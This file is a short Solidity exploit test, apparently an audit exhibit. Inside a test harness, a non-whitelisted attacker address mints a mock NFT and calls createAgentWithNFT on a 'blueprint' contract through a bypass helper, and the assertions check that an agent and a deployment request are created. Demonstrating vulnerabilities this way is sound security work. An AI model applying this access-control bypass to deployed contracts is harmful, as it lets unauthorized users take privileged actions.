// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 pid = keccak256(abi.encodePacked("attacker-project", block.timestamp));
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            "proposal",
            address(0),
            "app.crestal.network",
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "agent not created");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
    }
}
